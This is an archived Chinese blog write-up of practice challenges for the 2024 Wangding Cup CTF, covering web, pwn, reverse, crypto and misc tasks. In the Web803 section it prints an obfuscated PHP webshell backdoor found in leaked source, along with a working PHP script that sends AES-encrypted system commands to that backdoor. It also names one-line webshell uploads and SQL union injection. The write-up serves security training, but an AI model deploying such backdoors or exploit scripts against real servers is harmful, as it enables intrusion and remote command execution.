---
title: 2024网鼎杯赛前模拟训练
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/10/26/2024%E7%BD%91%E9%BC%8E%E6%9D%AF%E8%B5%9B%E5%89%8D%E6%A8%A1%E6%8B%9F%E8%AE%AD%E7%BB%83
published_at: '2024-10-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 前言：​ 参加了一下网鼎杯的赛前训练，题目还是很简单的，我web狗也能做其他方向的题，写个博客记录一下 Web：Web签到查看群公告，flag在最下面 Web801一道简单文件上传，传个一句话用蚁剑连接即可，不赘述。 Web802
  点击下方的公告，有id，尝试后是数字型sql联合注入，得到账号密码的MD5值解出来登录，...
license: 版权归原作者所有
content_hash: sha256:9e97cd3b821d7169928b33ce158c8da9621a40fcbd77c810e0094e38d6c53360
---

> **原文标题**：2024网鼎杯赛前模拟训练
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/10/26/2024%E7%BD%91%E9%BC%8E%E6%9D%AF%E8%B5%9B%E5%89%8D%E6%A8%A1%E6%8B%9F%E8%AE%AD%E7%BB%83>
> **发布日期**：2024-10-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 前言：

​ 参加了一下网鼎杯的赛前训练，题目还是很简单的，我web狗也能做其他方向的题，写个博客记录一下

![](./images/01.webp)

## Web：

#### Web签到

查看群公告，flag在最下面

#### Web801

一道简单文件上传，传个一句话用蚁剑连接即可，不赘述。

#### Web802

![](./images/02.webp)

点击下方的公告，有id，尝试后是数字型sql联合注入，得到账号密码的MD5值解出来登录，不赘述。

#### Web803

![](./images/03.webp)

扫目录存在源码泄露，wwwroot.zip解压可以得到一堆php文件，尝试访问这些php发现都是500

审计是不可能审计的，写个python脚本看看是不是都不能访问

```python
import os
from urllib import request

def get_files(directory):
    """Get a list of all files in the given directory and subdirectories."""
    return [os.path.join(root, file) for root, _, files in os.walk(directory) for file in files]

def build_url(file_path):
    """Build the URL from the given file path."""
    name = file_path.replace("D:\\下载\\wwwroot\\", "/")
    return f"http://xxx{name}"

def fetch_url(url):
    """Fetch the content from the URL and return it if the response is valid."""
    try:
        with request.urlopen(url) as response:
            if response.getcode() == 200:
                text = response.read().decode()
                return text  # Return the content if status code is 200
    except Exception as e:
       print("erro!")
    return None

def main():
    directory = "D:\\下载\\wwwroot"
    files = get_files(directory)

    for file in files:
        url = build_url(file)
        content = fetch_url(url)
        if content:  # Only print if content is returned (i.e., status code is 200)
            print(url)
            print(content)

if __name__ == "__main__":
    main()
```

最后发现只有describedssTest.php和index.html可以访问,找到入口了

打开phpstorm审计一下代码

```php
<?php
error_reporting(0);
header('Content-type: text/html; charset=utf-8');
$p8='3b7430adaed18facca7b799229138b7b';
$a8='TURNeU9UWTBOelUwTmprd05UUTVOR0ZLV1ZwdU9XSkZORmh2WnpoS1RrNW1jRTFrTkdjOVBRPT0=';
$d8='TURNeU9UWTBOelUwTmprd05UUTVOR012V1c5cVJXNXBkWEJyZDFsemJsQlpNMmRITjNaYWVFVnFPVWRqVnpoWlUyNXZNbmhDU21jd2RHTkxRazF2U1hvMU9FNUNWM2RNUjFWYVJuVnBiV3czUlVwUldFMTFhakp2VjJKS1NIVlJUMU5UYjNoSWExUk5hMlZXY21OdlRuaHVRMjlsVkV4aEwzbGpQUT09';
$v8='0329647546905494';
function e($D,$K){$cipher='aes-128-cbc';
    $encrypted=openssl_encrypt($D,$cipher,$K,0,$GLOBALS['v8']);
    $result=base64_encode($GLOBALS['v8'].$encrypted);
    $result=base64_encode($result);
    return $result;
}
function d($D, $K){$cipher='aes-128-cbc';
    $decodedData=base64_decode(base64_decode($D));
    $encryptedData=substr($decodedData, openssl_cipher_iv_length($cipher));
    $decrypted=openssl_decrypt($encryptedData,$cipher,$K,0,$GLOBALS['v8']);
    return $decrypted;
}
$a8=trim(d($a8,$p8));
ob_start();
$a8(trim(d($d8,$p8)));
$O=ob_get_contents();
ob_end_clean();
echo e($O,$p8);?>
```

aes加密和解密，看不出什么猫腻，有两个密文a8和d8，使用调试大法

![](./images/04.webp)

可以看到a8的值为`assert`

![](./images/05.webp)

d8的值为`@eval("if(md5(@\$_GET['id'])===\$p8){@eval(trim(d(\$_POST['d'],\$p8)));}")`

即

```php
eval(if(md5($_GET['id'])===$p8){
	eval(d($_POST['d'],$p8));
	})
```

结合`$a8(trim(d($d8,$p8)));`

此处存在后门(没想到还有这种后门)

可以看到会执行

`assert(@eval("if(md5(@\$_GET['id'])===\$p8){@eval(trim(d(\$_POST['d'],\$p8)));}"))`

要满足条件get传参id的md5值等于p8，强比较必须要相等了

然后post传入参数d，因为外面还套了一层d解密函数，所以命令d一定要为aes加密后的值

p8破解出来为20241026的两层MD5值

写一个脚本

```php
<?php
$p8='3b7430adaed18facca7b799229138b7b';
$v8='0329647546905494';
$url = "http://xxx/describedssTest.php?id=04c50eb4bc04c76311d03550ee2c1b71";
function d($D, $K){$cipher='aes-128-cbc';
    $decodedData=base64_decode(base64_decode($D));
    $encryptedData=substr($decodedData, openssl_cipher_iv_length($cipher));
    $decrypted=openssl_decrypt($encryptedData,$cipher,$K,0,$GLOBALS['v8']);
    return $decrypted;
}
function e($K){$cipher='aes-128-cbc';
    $D="system('cat /flag.txt');";
    $encrypted=openssl_encrypt($D,$cipher,$K,0,$GLOBALS['v8']);
    $result=base64_encode($GLOBALS['v8'].$encrypted);
    $result=base64_encode($result);
    return $result;
}

$d=e($p8);
$params = array(
    'd' => $d
);

//将参数数组拼接成字符串
$params = http_build_query($params);

$options = array(
    'http' => array(
        'method' => 'POST',
        'content' => $params,
        'timeout' => 60 //超时时间（单位：s）
    )
);
$context = stream_context_create($options);
$result = file_get_contents($url, false, $context);

echo d($result,$p8);
```

本地复现也是可以成功的

直接接出flag

![](./images/06.webp)

## Pwn

一道整数溢出题

```c
#include <stdio.h>
#include <stdlib.h>

int main() {
	char flag[32];
	FILE* f = fopen("flag", "r");
	if (f == NULL) {
		puts("flag not found");
		return 1;
	}
	fgets(flag, 32, f);
	fclose(f);

	setvbuf(stdout, 0, 2, 0);
	setvbuf(stdin, 0, 2, 0);
	printf("Input: ");
	char buffer[16];
	fgets(buffer, 16, stdin);
	int val = atoi(buffer);
	if (val < 0) {
		puts("Error: no negative numbers allowed!");
		return 1;
	}
	int doubled = 2 * val;
	printf("Doubled: %i\n", doubled);
	if (doubled == -100) {
		puts(flag);
	}
}
```

flag为32位，我们输入的int类型的val不能小于0，最后int类型的doubled要为-100

doubled为2倍val，构造整数溢出

64位的机器中int类型的范围为-2147483648～2147483647

输入一个不超过范围的整数，但是乘以2为-100可以尝试出来

最后val=2147483598

![](./images/07.webp)

## Reverse

```java
import java.util.Scanner;

class ReverseEngineeringChallenge {
    public static void main(String args[]) {
        Scanner scanner = new Scanner(System.in);
        System.out.print("Enter password: ");
        String userInput = scanner.next();
        if (checkPassword(userInput)) {
            System.out.println("Access granted.");
        } else {
            System.out.println("Access denied!");
        }
    }

    public static boolean checkPassword(String password) {
        return password.length() == 20 &&
                password.charAt(0) == 'f' &&
                password.charAt(11) == '_' &&
                password.charAt(1) == 'l' &&
                password.charAt(6) == '0' &&
                password.charAt(3) == 'g' &&
                password.charAt(8) == '4' &&
                password.charAt(4) == '{' &&
                password.charAt(9) == '_' &&
                password.charAt(7) == '2' &&
                password.charAt(10) == '_' &&
                password.charAt(2) == 'a' &&
                password.charAt(12) == '_' &&
                password.charAt(5) == '2' &&
                password.charAt(17) == 'B' &&
                password.charAt(14) == '_' &&
                password.charAt(18) == '!' &&
                password.charAt(16) == '_' &&
                password.charAt(19) == '}' &&
                password.charAt(15) == 'D' &&
                password.charAt(13) == 'W';
    }
}
```

这题感觉没什么意思，观察可以发现按顺序就可以得到flag

## Crypto

#### crypto001

附件丢了，不过解法应该是偏移为10的凯撒

#### crypto002

010editor打开翻到最后有base64密文d2RmbGFne2RlNjA1YTM3NDZmZGM5MTl9

解密得到flag

![](./images/08.webp)

## Misc

日志分析，搜索{即可找到flag
